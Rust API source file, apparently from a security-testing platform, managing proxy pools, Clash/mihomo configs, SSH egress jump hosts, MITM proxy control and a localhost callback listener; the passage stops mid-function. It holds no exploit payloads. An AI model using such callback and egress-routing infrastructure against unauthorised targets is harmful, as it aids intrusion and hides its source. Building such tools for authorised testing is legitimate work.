//! P2 基础设施接口：MITM 代理控制、代理池/Clash/SSH 出口、回连 listener、原生 C2、Payload Lab、OAST、
//! TLS 证书（自签/导入/ACME 订单/MITM CA）、宿主环境安装修复（hostenv/hostd）、自更新、i18n、遥测。

use crate::auth::{CurrentUser, require};
use crate::state::{AppState, ListenerHandle};
use crate::util::{ApiResp, body_i64, body_str, client_ip, db_err, json_ok, mask_key};
use axum::extract::{Path, Query, State};
use axum::http::header::{CONTENT_DISPOSITION, CONTENT_TYPE};
use axum::http::{HeaderMap, StatusCode};
use axum::response::{IntoResponse, Response};
use axum::{Extension, Json};
use ruoyi_core::crypto::{seal_secret, sha256_hex};
use ruoyi_core::response::{ApiError, RuoYi};
use ruoyi_core::time::now_string;
use ruoyi_store::db::parse_ids;
use serde_json::{Value, json};
use std::collections::HashMap;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;

// ==================== 通用辅助 ====================

pub(crate) fn base_url(state: &AppState) -> String {
    if !state.config.public_base_url.is_empty() {
        state.config.public_base_url.clone()
    } else {
        format!("http://{}", state.config.addr)
    }
}

fn parse_host_port(input: &str, default_port: u16) -> (String, u16) {
    let s = input.trim();
    let rest = s.split("://").nth(1).unwrap_or(s);
    let authority = rest.split('/').next().unwrap_or("");
    let authority = authority.rsplit('@').next().unwrap_or(authority);
    if let Some((h, p)) = authority.rsplit_once(':') {
        if let Ok(port) = p.parse::<u16>() {
            return (h.trim_matches(['[', ']']).to_string(), port);
        }
    }
    (authority.trim_matches(['[', ']']).to_string(), default_port)
}

async fn tcp_check(host: &str, port: u16, timeout_ms: u64) -> Result<u64, String> {
    let started = Instant::now();
    match tokio::time::timeout(
        Duration::from_millis(timeout_ms),
        tokio::net::TcpStream::connect((host, port)),
    )
    .await
    {
        Ok(Ok(_)) => Ok(started.elapsed().as_millis() as u64),
        Ok(Err(e)) => Err(format!("连接失败: {e}")),
        Err(_) => Err("连接超时".into()),
    }
}

fn proxy_row(mut r: Value) -> Value {
    if let Some(obj) = r.as_object_mut() {
        let en = obj.get("enabled").and_then(|v| v.as_i64()).unwrap_or(1) != 0;
        obj.insert("enabled".into(), json!(en));
    }
    r
}

// ==================== 代理池 ====================

const PROXY_COLS: &str = "proxy_id AS proxyId, url, kind, source, status, latency_ms AS latencyMs, fail_count AS failCount, enabled, last_check AS lastCheck, remark, create_time AS createTime";

pub async fn proxy_list(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Query(q): Query<HashMap<String, String>>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let mut where_sql = String::from("1=1");
    let mut params: Vec<Value> = vec![];
    if let Some(s) = q.get("status") {
        if !s.trim().is_empty() {
            where_sql.push_str(" AND status = ?");
            params.push(json!(s.trim()));
        }
    }
    let sql = format!(
        "SELECT {PROXY_COLS} FROM biz_proxy WHERE {where_sql} ORDER BY enabled DESC, latency_ms ASC, proxy_id ASC"
    );
    let rows = state.db.query_json(&sql, &params).map_err(db_err)?;
    json_ok(RuoYi::ok_data(Value::Array(
        rows.into_iter().map(proxy_row).collect(),
    )))
}

pub async fn proxy_add(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let url = body_str(&body, "url");
    if url.is_empty() {
        return Err(ApiError::bad_request("url 不能为空"));
    }
    let kind = {
        let k = body_str(&body, "kind");
        if k.is_empty() {
            if url.starts_with("socks5") {
                "socks5".into()
            } else {
                "http".into()
            }
        } else {
            k
        }
    };
    let id = state
        .db
        .insert(
            "biz_proxy",
            &[
                ("url", json!(url)),
                ("kind", json!(kind)),
                (
                    "source",
                    json!(if body_str(&body, "source").is_empty() {
                        "manual".into()
                    } else {
                        body_str(&body, "source")
                    }),
                ),
                ("status", json!("unchecked")),
                (
                    "enabled",
                    json!(
                        body.get("enabled")
                            .and_then(|v| v.as_bool())
                            .unwrap_or(true)
                    ),
                ),
                ("remark", json!(body_str(&body, "remark"))),
                ("create_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data("新增成功", json!({ "proxyId": id })))
}

pub async fn proxy_edit(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    state
        .db
        .update(
            "biz_proxy",
            "proxy_id",
            body_i64(&body, "proxyId"),
            &[
                ("url", json!(body_str(&body, "url"))),
                ("kind", json!(body_str(&body, "kind"))),
                (
                    "enabled",
                    json!(
                        body.get("enabled")
                            .and_then(|v| v.as_bool())
                            .unwrap_or(true)
                    ),
                ),
                ("remark", json!(body_str(&body, "remark"))),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg("修改成功"))
}

pub async fn proxy_delete(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(ids): Path<String>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    state
        .db
        .delete_ids("biz_proxy", "proxy_id", &parse_ids(&ids))
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg("删除成功"))
}

fn normalize_proxy_line(line: &str) -> Option<(String, String)> {
    let t = line.trim();
    if t.is_empty() || t.starts_with('#') || t.starts_with("//") {
        return None;
    }
    if t.starts_with("socks5://") || t.starts_with("socks5h://") {
        return Some((t.replace("socks5h://", "socks5://"), "socks5".into()));
    }
    if t.starts_with("http://") || t.starts_with("https://") {
        return Some((t.to_string(), "http".into()));
    }
    // host:port 默认按 http 代理处理
    if t.contains(':') && !t.contains(' ') {
        let (h, p) = parse_host_port(t, 0);
        if !h.is_empty() && p > 0 {
            return Some((format!("http://{h}:{p}"), "http".into()));
        }
    }
    None
}

pub async fn proxy_bulk(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let mut lines: Vec<String> = Vec::new();
    match body.get("urls") {
        Some(Value::Array(arr)) => {
            lines.extend(arr.iter().filter_map(|v| v.as_str().map(|s| s.to_string())))
        }
        _ => {}
    }
    if let Some(text) = body.get("text").and_then(|v| v.as_str()) {
        lines.extend(text.lines().map(|l| l.to_string()));
    }
    let mut added = 0usize;
    let mut skipped = 0usize;
    for line in lines {
        match normalize_proxy_line(&line) {
            Some((url, kind)) => {
                let exists = state
                    .db
                    .query_i64(
                        "SELECT COUNT(*) FROM biz_proxy WHERE url = ?",
                        &[json!(url)],
                    )
                    .unwrap_or(0);
                if exists > 0 {
                    skipped += 1;
                    continue;
                }
                state
                    .db
                    .insert(
                        "biz_proxy",
                        &[
                            ("url", json!(url)),
                            ("kind", json!(kind)),
                            ("source", json!("bulk")),
                            ("status", json!("unchecked")),
                            ("enabled", json!(1)),
                            ("create_time", json!(now_string())),
                        ],
                    )
                    .map_err(db_err)?;
                added += 1;
            }
            None => skipped += 1,
        }
    }
    json_ok(RuoYi::ok_msg_data(
        &format!("导入 {added} 个代理，跳过 {skipped} 行"),
        json!({ "added": added, "skipped": skipped }),
    ))
}

/// POST /business/proxypool/check — 检测代理连通性（TCP 探测 host:port，可选 checkUrl 走 HTTP 代理请求）
pub async fn proxy_check(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let check_url = body_str(&body, "checkUrl");
    let targets: Vec<Value> = if let Some(pid) = body.get("proxyId").and_then(|v| v.as_i64()) {
        state
            .db
            .query_json(
                &format!("SELECT {PROXY_COLS} FROM biz_proxy WHERE proxy_id = ?"),
                &[json!(pid)],
            )
            .map_err(db_err)?
    } else if let Some(url) = body.get("url").and_then(|v| v.as_str()) {
        vec![json!({ "proxyId": 0, "url": url })]
    } else {
        state
            .db
            .query_json(
                &format!("SELECT {PROXY_COLS} FROM biz_proxy ORDER BY proxy_id"),
                &[],
            )
            .map_err(db_err)?
    };
    let mut results = Vec::new();
    for t in targets {
        let url = t["url"].as_str().unwrap_or("").to_string();
        let pid = t["proxyId"].as_i64().unwrap_or(0);
        let (host, port) = parse_host_port(&url, 8080);
        let (status, latency, detail) = if !check_url.is_empty() {
            match reqwest::Client::builder()
                .timeout(Duration::from_secs(6))
                .build()
            {
                Ok(client) => match reqwest::Proxy::all(&url) {
                    Ok(proxy) => {
                        let started = Instant::now();
                        let c2 = reqwest::Client::builder()
                            .timeout(Duration::from_secs(6))
                            .proxy(proxy)
                            .build()
                            .unwrap_or(client);
                        match c2.get(&check_url).send().await {
                            Ok(resp) if resp.status().is_success() => (
                                "ok".to_string(),
                                started.elapsed().as_millis() as i64,
                                format!("HTTP {}", resp.status().as_u16()),
                            ),
                            Ok(resp) => (
                                "failed".to_string(),
                                0,
                                format!("HTTP {}", resp.status().as_u16()),
                            ),
                            Err(e) => ("failed".to_string(), 0, e.to_string()),
                        }
                    }
                    Err(e) => ("failed".to_string(), 0, e.to_string()),
                },
                Err(e) => ("failed".to_string(), 0, e.to_string()),
            }
        } else {
            match tcp_check(&host, port, 2500).await {
                Ok(ms) => (
                    "ok".to_string(),
                    ms as i64,
                    format!("TCP {host}:{port} 可达"),
                ),
                Err(e) => ("failed".to_string(), 0, e),
            }
        };
        if pid > 0 {
            if status == "ok" {
                let _ = state.db.update(
                    "biz_proxy",
                    "proxy_id",
                    pid,
                    &[
                        ("status", json!("ok")),
                        ("latency_ms", json!(latency)),
                        ("fail_count", json!(0)),
                        ("last_check", json!(now_string())),
                    ],
                );
            } else {
                let _ = state.db.update(
                    "biz_proxy",
                    "proxy_id",
                    pid,
                    &[
                        ("status", json!("failed")),
                        ("last_check", json!(now_string())),
                    ],
                );
            }
        }
        results.push(json!({ "proxyId": pid, "url": url, "status": status, "latencyMs": latency, "detail": detail }));
    }
    json_ok(RuoYi::ok_data(Value::Array(results)))
}

/// POST /business/proxypool/detect-local — 探测本机常见代理端口
pub async fn proxy_detect_local(
    State(_state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let ports = [7890u16, 7891, 7897, 1080, 10808, 10809, 8080, 8888];
    let mut found = Vec::new();
    for p in ports {
        if let Ok(ms) = tcp_check("127.0.0.1", p, 300).await {
            found.push(
                json!({ "url": format!("http://127.0.0.1:{p}"), "port": p, "latencyMs": ms }),
            );
        }
    }
    json_ok(RuoYi::ok_data(Value::Array(found)))
}

/// POST /business/proxypool/subscription/fetch — 拉取订阅（纯文本 / base64 / host:port 列表）并入库
pub async fn proxy_subscription_fetch(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let url = body_str(&body, "url");
    if url.is_empty() {
        return Err(ApiError::bad_request("url 不能为空"));
    }
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(15))
        .build()
        .map_err(|e| ApiError::error(e.to_string()))?;
    let text = client
        .get(&url)
        .send()
        .await
        .map_err(|e| ApiError::error(format!("拉取订阅失败: {e}")))?
        .text()
        .await
        .map_err(|e| ApiError::error(e.to_string()))?;
    // 兼容 base64 订阅内容：仅当文本整体是 base64 字符集且不含明文代理行时才尝试解码
    use base64::Engine;
    let trimmed = text.trim();
    let looks_base64 = !trimmed.contains("://")
        && !trimmed.contains(':')
        && trimmed.len() >= 8
        && trimmed.bytes().all(|b| {
            b.is_ascii_alphanumeric()
                || b == b'+'
                || b == b'/'
                || b == b'='
                || b == b'\n'
                || b == b'\r'
        });
    let decoded = if looks_base64 {
        base64::engine::general_purpose::STANDARD
            .decode(trimmed.as_bytes())
            .ok()
            .and_then(|b| String::from_utf8(b).ok())
            .filter(|s| !s.trim().is_empty())
            .unwrap_or_else(|| text.clone())
    } else {
        text.clone()
    };
    let mut added = 0usize;
    for line in decoded.lines() {
        if let Some((proxy_url, kind)) = normalize_proxy_line(line) {
            let exists = state
                .db
                .query_i64(
                    "SELECT COUNT(*) FROM biz_proxy WHERE url = ?",
                    &[json!(proxy_url)],
                )
                .unwrap_or(0);
            if exists > 0 {
                continue;
            }
            state
                .db
                .insert(
                    "biz_proxy",
                    &[
                        ("url", json!(proxy_url)),
                        ("kind", json!(kind)),
                        ("source", json!("subscription")),
                        ("status", json!("unchecked")),
                        ("enabled", json!(1)),
                        ("create_time", json!(now_string())),
                    ],
                )
                .map_err(db_err)?;
            added += 1;
        }
    }
    json_ok(RuoYi::ok_msg_data(
        &format!("订阅解析完成，新增 {added} 个代理"),
        json!({ "added": added }),
    ))
}

// ==================== mihomo（Clash） ====================

async fn mihomo_binary() -> Option<String> {
    for bin in ["mihomo", "clash-meta", "clash"] {
        let mut cmd = tokio::process::Command::new(bin);
        cmd.arg("-v")
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped());
        if let Ok(Ok(out)) = tokio::time::timeout(Duration::from_millis(1200), cmd.output()).await {
            if out.status.success() {
                let text = String::from_utf8_lossy(&out.stdout).trim().to_string();
                return Some(if text.is_empty() {
                    bin.to_string()
                } else {
                    format!("{bin}: {text}")
                });
            }
        }
    }
    None
}

pub async fn mihomo_status(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let binary = mihomo_binary().await;
    let running = {
        let mut guard = state.mihomo.child.lock();
        if let Some(child) = guard.as_mut() {
            match child.try_wait() {
                Ok(Some(_)) => {
                    *guard = None;
                    false
                }
                _ => true,
            }
        } else {
            false
        }
    };
    let proxies = state
        .db
        .query_i64("SELECT COUNT(*) FROM biz_proxy WHERE enabled = 1", &[])
        .unwrap_or(0);
    json_ok(RuoYi::ok_data(json!({
        "installed": binary.is_some(),
        "binary": binary,
        "running": running,
        "enabledProxies": proxies,
        "mixedPort": 7890,
        "note": "mihomo 内核需在运行环境安装（或宿主机提供）；配置文件由 /business/proxypool/mihomo/config 生成"
    })))
}

/// 根据启用代理生成 mihomo/Clash 配置并写入 data/mihomo/config.yaml，返回 (路径, yaml, 代理数)。
fn generate_mihomo_config(state: &AppState) -> Result<(String, String, usize), ApiError> {
    let rows = state
        .db
        .query_json("SELECT url, kind FROM biz_proxy WHERE enabled = 1 ORDER BY latency_ms ASC, proxy_id ASC", &[])
        .map_err(db_err)?;
    let mut yaml = String::from(
        "mixed-port: 7890\nallow-lan: false\nmode: rule\nlog-level: info\nproxies://n",
    );
    let mut names = Vec::new();
    if rows.is_empty() {
        yaml.push_str("  []\n");
    } else {
        for (i, r) in rows.iter().enumerate() {
            let url = r["url"].as_str().unwrap_or("");
            let (host, port) = parse_host_port(url, 8080);
            let name = format!("ruoyi-{}", i + 1);
            let ty = if url.starts_with("socks5") {
                "socks5"
            } else {
                "http"
            };
            yaml.push_str(&format!(
                "  - name: {name}\n    type: {ty}\n    server: {host}\n    port: {port}\n"
            ));
            names.push(name);
        }
    }
    yaml.push_str("proxy-groups://n  - name: PROXY\n    type: select\n    proxies://n");
    for n in &names {
        yaml.push_str(&format!("      - {n}\n"));
    }
    yaml.push_str("rules://n  - MATCH,PROXY\n");
    let dir = state.config.data_dir.join("mihomo");
    let _ = std::fs::create_dir_all(&dir);
    let path = dir.join("config.yaml");
    let _ = std::fs::write(&path, yaml.as_bytes());
    Ok((path.display().to_string(), yaml, names.len()))
}

/// GET /business/proxypool/mihomo/config — 根据启用代理生成 mihomo/Clash 配置并写入 data/mihomo/config.yaml
pub async fn mihomo_config(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let (path, yaml, count) = generate_mihomo_config(&state)?;
    json_ok(RuoYi::ok_data(
        json!({ "path": path, "yaml": yaml, "proxies": count }),
    ))
}

pub async fn mihomo_install(
    State(_state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    match mihomo_binary().await {
        Some(bin) => json_ok(RuoYi::ok_msg_data(
            "mihomo 已安装",
            json!({ "installed": true, "binary": bin }),
        )),
        None => json_ok(RuoYi::ok_msg_data(
            "未检测到 mihomo 内核：请从官方发布页下载并放到 PATH（或使用代理池 + 原生 HTTP 工具直连出口）",
            json!({ "installed": false }),
        )),
    }
}

pub async fn mihomo_start(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let Some(_) = mihomo_binary().await else {
        return Err(ApiError::warn(
            "未检测到 mihomo 内核，无法启动；可先调用 /business/proxypool/mihomo/config 生成配置",
        ));
    };
    let dir = state.config.data_dir.join("mihomo");
    let cfg = dir.join("config.yaml");
    if !cfg.exists() {
        let _ = generate_mihomo_config(&state)?;
    }
    let mut guard = state.mihomo.child.lock();
    if guard.is_some() {
        return json_ok(RuoYi::ok_msg("mihomo 已在运行"));
    }
    let child = tokio::process::Command::new("mihomo")
        .arg("-d")
        .arg(&dir)
        .arg("-f")
        .arg(&cfg)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .map_err(|e| ApiError::error(format!("启动 mihomo 失败: {e}")))?;
    *guard = Some(child);
    json_ok(RuoYi::ok_msg("mihomo 已启动（mixed-port 7890）"))
}

pub async fn mihomo_stop(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let child = state.mihomo.child.lock().take();
    if let Some(mut c) = child {
        let _ = c.kill().await;
    }
    json_ok(RuoYi::ok_msg("mihomo 已停止"))
}

pub async fn mihomo_delays(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let rows = state
        .db
        .query_json("SELECT proxy_id AS proxyId, url, latency_ms AS latencyMs, status FROM biz_proxy WHERE enabled = 1 ORDER BY latency_ms ASC", &[])
        .map_err(db_err)?;
    json_ok(RuoYi::ok_data(Value::Array(rows)))
}

// ==================== SSH 跳板出口 ====================

const EGRESS_COLS: &str = "egress_id AS egressId, name, host, port, username, auth_type AS authType, status, last_check AS lastCheck, remark, create_time AS createTime";

pub async fn egress_ssh_list(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let rows = state
        .db
        .query_json(
            &format!("SELECT {EGRESS_COLS} FROM biz_egress_ssh ORDER BY egress_id"),
            &[],
        )
        .map_err(db_err)?;
    let active = state
        .db
        .config_by_key("biz.egress.active")
        .ok()
        .flatten()
        .and_then(|v| v.parse::<i64>().ok())
        .unwrap_or(0);
    let mut rows = rows;
    for r in rows.iter_mut() {
        if let Some(obj) = r.as_object_mut() {
            let id = obj.get("egressId").and_then(|v| v.as_i64()).unwrap_or(0);
            obj.insert("secret".into(), json!("********"));
            obj.insert("active".into(), json!(id == active));
        }
    }
    json_ok(RuoYi::ok_data(Value::Array(rows)))
}

pub async fn egress_ssh_add(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let name = body_str(&body, "name");
    let host = body_str(&body, "host");
    if name.is_empty() || host.is_empty() {
        return Err(ApiError::bad_request("name 与 host 不能为空"));
    }
    let port = body_i64(&body, "port").max(1) as u16;
    let auth_type = {
        let t = body_str(&body, "authType");
        if t.is_empty() { "password".into() } else { t }
    };
    let secret_plain = {
        let s = body_str(&body, "secret");
        if s.is_empty() {
            body_str(&body, "password")
        } else {
            s
        }
    };
    let sealed = if secret_plain.is_empty() {
        String::new()
    } else {
        seal_secret(state.config.jwt_secret.as_bytes(), &secret_plain)
    };
    let id = state
        .db
        .insert(
            "biz_egress_ssh",
            &[
                ("name", json!(name)),
                ("host", json!(host)),
                ("port", json!(port)),
                ("username", json!(body_str(&body, "username"))),
                ("auth_type", json!(auth_type)),
                ("secret", json!(sealed)),
                ("status", json!("stopped")),
                ("remark", json!(body_str(&body, "remark"))),
                ("create_time", json!(now_string())),
                ("update_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data("新增成功", json!({ "egressId": id })))
}

pub async fn egress_ssh_delete(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(egress_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    state
        .db
        .delete_ids("biz_egress_ssh", "egress_id", &[egress_id])
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg("删除成功"))
}

async fn egress_probe(state: &AppState, egress_id: i64) -> Result<Value, ApiError> {
    let Some(row) = state
        .db
        .query_one(
            "SELECT host, port, username FROM biz_egress_ssh WHERE egress_id = ?",
            &[json!(egress_id)],
        )
        .map_err(db_err)?
    else {
        return Err(ApiError::not_found("SSH 跳板不存在"));
    };
    let host = row["host"].as_str().unwrap_or("");
    let port = row["port"].as_i64().unwrap_or(22) as u16;
    match tcp_check(host, port, 3000).await {
        Ok(ms) => {
            let _ = state.db.update(
                "biz_egress_ssh",
                "egress_id",
                egress_id,
                &[
                    ("status", json!("ready")),
                    ("last_check", json!(now_string())),
                    ("update_time", json!(now_string())),
                ],
            );
            Ok(
                json!({ "egressId": egress_id, "reachable": true, "latencyMs": ms, "status": "ready", "detail": format!("{host}:{port} TCP 可达（SSH 隧道由运行时/系统 ssh 客户端承载）") }),
            )
        }
        Err(e) => {
            let _ = state.db.update(
                "biz_egress_ssh",
                "egress_id",
                egress_id,
                &[
                    ("status", json!("failed")),
                    ("last_check", json!(now_string())),
                    ("update_time", json!(now_string())),
                ],
            );
            Ok(
                json!({ "egressId": egress_id, "reachable": false, "status": "failed", "detail": e }),
            )
        }
    }
}

pub async fn egress_ssh_start(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(egress_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let v = egress_probe(&state, egress_id).await?;
    json_ok(RuoYi::ok_msg_data("SSH 跳板已探测并置为就绪", v))
}

pub async fn egress_ssh_test(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(egress_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let v = egress_probe(&state, egress_id).await?;
    json_ok(RuoYi::ok_data(v))
}

pub async fn egress_ssh_stop(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(egress_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    state
        .db
        .update(
            "biz_egress_ssh",
            "egress_id",
            egress_id,
            &[
                ("status", json!("stopped")),
                ("update_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg("已停止"))
}

pub async fn egress_ssh_use(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(egress_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    if state
        .db
        .query_one(
            "SELECT egress_id AS id FROM biz_egress_ssh WHERE egress_id = ?",
            &[json!(egress_id)],
        )
        .map_err(db_err)?
        .is_none()
    {
        return Err(ApiError::not_found("SSH 跳板不存在"));
    }
    let exists = state
        .db
        .query_one(
            "SELECT config_id AS id FROM sys_config WHERE config_key = 'biz.egress.active'",
            &[],
        )
        .map_err(db_err)?;
    if exists.is_some() {
        state
            .db
            .execute(
                "UPDATE sys_config SET config_value = ? WHERE config_key = 'biz.egress.active'",
                &[json!(egress_id.to_string())],
            )
            .map_err(db_err)?;
    } else {
        state
            .db
            .insert(
                "sys_config",
                &[
                    ("config_name", json!("当前激活的 SSH 跳板出口")),
                    ("config_key", json!("biz.egress.active")),
                    ("config_value", json!(egress_id.to_string())),
                    ("config_type", json!("N")),
                    ("create_by", json!(user.user_name)),
                    ("create_time", json!(now_string())),
                ],
            )
            .map_err(db_err)?;
    }
    json_ok(RuoYi::ok_msg("已设为当前出口"))
}

/// GET /business/task/{task_id}/egress — 只读出口回执（首次查询时冻结写入 biz_task_egress）
pub async fn task_egress(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(task_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let Some(task) = state.db.get_task(task_id).map_err(db_err)? else {
        return Err(ApiError::not_found("任务不存在"));
    };
    if let Some(row) = state
        .db
        .query_one(
            "SELECT receipt FROM biz_task_egress WHERE task_id = ?",
            &[json!(task_id)],
        )
        .map_err(db_err)?
    {
        if let Some(s) = row["receipt"].as_str() {
            if let Ok(v) = serde_json::from_str::<Value>(s) {
                return json_ok(RuoYi::ok_data(v));
            }
        }
    }
    let enabled_proxies = state
        .db
        .query_i64("SELECT COUNT(*) FROM biz_proxy WHERE enabled = 1", &[])
        .unwrap_or(0);
    let total_proxies = state
        .db
        .query_i64("SELECT COUNT(*) FROM biz_proxy", &[])
        .unwrap_or(0);
    let active_egress = state
        .db
        .config_by_key("biz.egress.active")
        .ok()
        .flatten()
        .unwrap_or_default();
    let egress_name = if active_egress.is_empty() {
        String::new()
    } else {
        state
            .db
            .query_one(
                "SELECT name FROM biz_egress_ssh WHERE egress_id = ?",
                &[json!(active_egress.parse::<i64>().unwrap_or(0))],
            )
            .ok()
            .flatten()
            .and_then(|r| r["name"].as_str().map(|s| s.to_string()))
            .unwrap_or_default()
    };
    let mitm_running = state.mitm.running.lock().is_some();
    let receipt = json!({
        "taskId": task_id,
        "taskName": task.task_name,
        "role": "worker",
        "mode": task.mode,
        "capture": if mitm_running { "mitm_proxy" } else { "native_http" },
        "mitmProxy": crate::mitm::proxy_status(&state),
        "proxyPool": { "total": total_proxies, "enabled": enabled_proxies, "policy": "优先延迟最低的启用代理；全部熔断/停用则失败关闭" },
        "sshEgress": if egress_name.is_empty() { Value::Null } else { json!({ "egressId": active_egress, "name": egress_name }) },
        "ua": "ruoyi-agent/1.0 (+BabelTele)",
        "babelTeleTier": task.babel_tier,
        "frozenAt": now_string()
    });
    let _ = state
        .db
        .delete_where("biz_task_egress", "task_id = ?", &[json!(task_id)]);
    let _ = state.db.insert(
        "biz_task_egress",
        &[
            ("task_id", json!(task_id)),
            ("role", json!("worker")),
            ("capture", json!(receipt["capture"].as_str().unwrap_or(""))),
            (
                "proxy_pool",
                json!(format!("{enabled_proxies}/{total_proxies}")),
            ),
            ("ua", json!("ruoyi-agent/1.0 (+BabelTele)")),
            ("receipt", json!(receipt)),
            ("create_time", json!(now_string())),
        ],
    );
    json_ok(RuoYi::ok_data(receipt))
}

// ==================== MITM 代理控制 ====================

pub async fn mitm_start(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let port = body.get("port").and_then(|v| v.as_u64()).unwrap_or(0) as u16;
    let v = crate::mitm::start_proxy(&state, port)?;
    json_ok(RuoYi::ok_msg_data("MITM 记录代理已启动", v))
}

pub async fn mitm_stop(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let stopped = crate::mitm::stop_proxy(&state);
    json_ok(RuoYi::ok_msg(if stopped {
        "MITM 记录代理已停止"
    } else {
        "MITM 记录代理未在运行"
    }))
}

pub async fn mitm_status(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    json_ok(RuoYi::ok_data(crate::mitm::proxy_status(&state)))
}

// ==================== 回连 listener ====================

pub async fn listener_list(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let running = state.listeners.list();
    let mut out = Vec::new();
    for (name, h) in running {
        let sessions = state
            .db
            .query_i64(
                "SELECT COUNT(*) FROM biz_listener_session WHERE listener = ?",
                &[json!(name)],
            )
            .unwrap_or(0);
        out.push(json!({ "name": name, "port": h.port, "addr": format!("127.0.0.1:{}", h.port), "mode": h.mode, "callbackAddr": h.callback, "running": true, "sessions": sessions }));
    }
    json_ok(RuoYi::ok_data(Value::Array(out)))
}

/// POST /business/listener/start — 启动 TCP 回连接收器（port=0 时随机端口）
pub async fn listener_start(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let name = {
        let n = body_str(&body, "name");
        if n.is_empty() {
            format!(
                "listener-{}",
                &uuid::Uuid::new_v4().simple().to_string()[..6]
            )
        } else {
            n
        }
    };
    if state.listeners.get(&name).is_some() {
        return Err(ApiError::warn(format!("listener {name} 已在运行")));
    }
    let port = body.get("port").and_then(|v| v.as_u64()).unwrap_or(0) as u16;
    let mode = {
        let m = body_str(&body, "mode").to_lowercase();
        if m.is_empty() { "direct".into() } else { m }
    };
    if !matches!(mode.as_str(), "direct" | "manual" | "ssh") {
        return Err(ApiError::bad_request("mode 仅支持 direct/manual/ssh"));
    }
    let listener = TcpListener::bind(("127.0.0.1", port))
        .await
        .map_err(|e| ApiError::error(format!("监听失败: {e}")))?;
    let local_port = listener
        .local_addr()
        .map_err(|e| ApiError::error(e.to_string()))?
        .port();
    let stop = Arc::new(AtomicBool::new(false));
    let stop2 = stop.clone();
    let st = state.clone();
    let name2 = name.clone();
    tokio::spawn(async move {
        loop {
            if stop2.load(Ordering::SeqCst) {
                break;
            }
            match tokio::time::timeout(Duration::from_millis(200), listener.accept()).await {
                Ok(Ok((mut stream, peer))) => {
                    let mut buf = vec![0u8; 512];
                    let n = match tokio::time::timeout(
                        Duration::from_millis(400),
                        stream.read(&mut buf),
                    )
                    .await
                    {
                        Ok(Ok(n)) => n,
                        _ => 0,
                    };
                    let raw = &buf[..n];
